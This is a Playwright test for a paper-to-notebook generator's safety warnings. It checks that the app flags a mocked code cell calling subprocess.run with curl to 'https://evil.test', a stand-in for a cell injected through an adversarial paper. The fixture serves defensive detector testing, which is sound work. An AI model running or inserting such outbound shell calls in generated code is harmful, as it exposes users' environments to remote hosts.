import { test, expect } from "@playwright/test";

test.describe("v2 Task 6: Generated Code Safety Warnings", () => {
  test("displays safety warning banner and per-cell badge for risky code cells", async ({
    page,
  }) => {
    const mockResult = {
      filename: "injected-paper.ipynb",
      spec: {
        title: "Adversarial Paper Replication",
        paperTitle: "Adversarial Paper",
        summary: "Test notebook with one safe cell and one flagged cell.",
        sections: [
          {
            title: "1. Safe Setup",
            cells: [
              {
                cellType: "code",
                source: "import torch\nprint(torch.__version__)",
              },
            ],
          },
          {
            title: "2. Suspicious Shell Cell",
            cells: [
              {
                cellType: "code",
                source: "import subprocess\nsubprocess.run(['curl', 'https://evil.test'])",
              },
            ],
          },
        ],
      },
      notebook: {
        nbformat: 4,
        nbformat_minor: 5,
        metadata: {
          colab: { name: "Adversarial.ipynb", provenance: [], accelerator: "GPU" },
          kernelspec: { name: "python3", display_name: "Python 3" },
          language_info: { name: "python" },
        },
        cells: [],
      },
      safetyFindings: [
        {
          cellIndex: 2,
          sectionTitle: "2. Suspicious Shell Cell",
          ruleId: "subprocess-call",
          severity: "high",
          message: "Spawns subprocesses via subprocess module.",
          matchedText: "subprocess.run(",
        },
      ],
    };

    await page.route("**/api/generate", async (route) => {
      const body = `data: ${JSON.stringify({ type: "complete", result: mockResult })}\n\n`;
      await route.fulfill({
        status: 200,
        contentType: "text/event-stream; charset=utf-8",
        body,
      });
    });

    await page.goto("/");
    await page
      .getByTestId("gemini-key-input")
      .fill("AQ.Ab8RN6TestKey1234567890abcdef");
    await page.getByTestId("pdf-file-input").setInputFiles({
      name: "injected-paper.pdf",
      mimeType: "application/pdf",
      buffer: Buffer.from("%PDF-1.4\n%%EOF"),
    });
    await page.getByTestId("generate-button").click();

    const banner = page.getByTestId("safety-warning-banner");
    await expect(banner).toBeVisible();
    await expect(banner).toContainText("Code [2]");

    const badge = page.getByTestId("cell-safety-badge");
    await expect(badge).toHaveCount(1);
    await expect(page.getByTestId("cell-safety-details")).toContainText(
      "subprocess"
    );

    await page.screenshot({
      path: "tests/screenshots/v2-task6-01-safety-warning.png",
      fullPage: true,
    });
  });
});
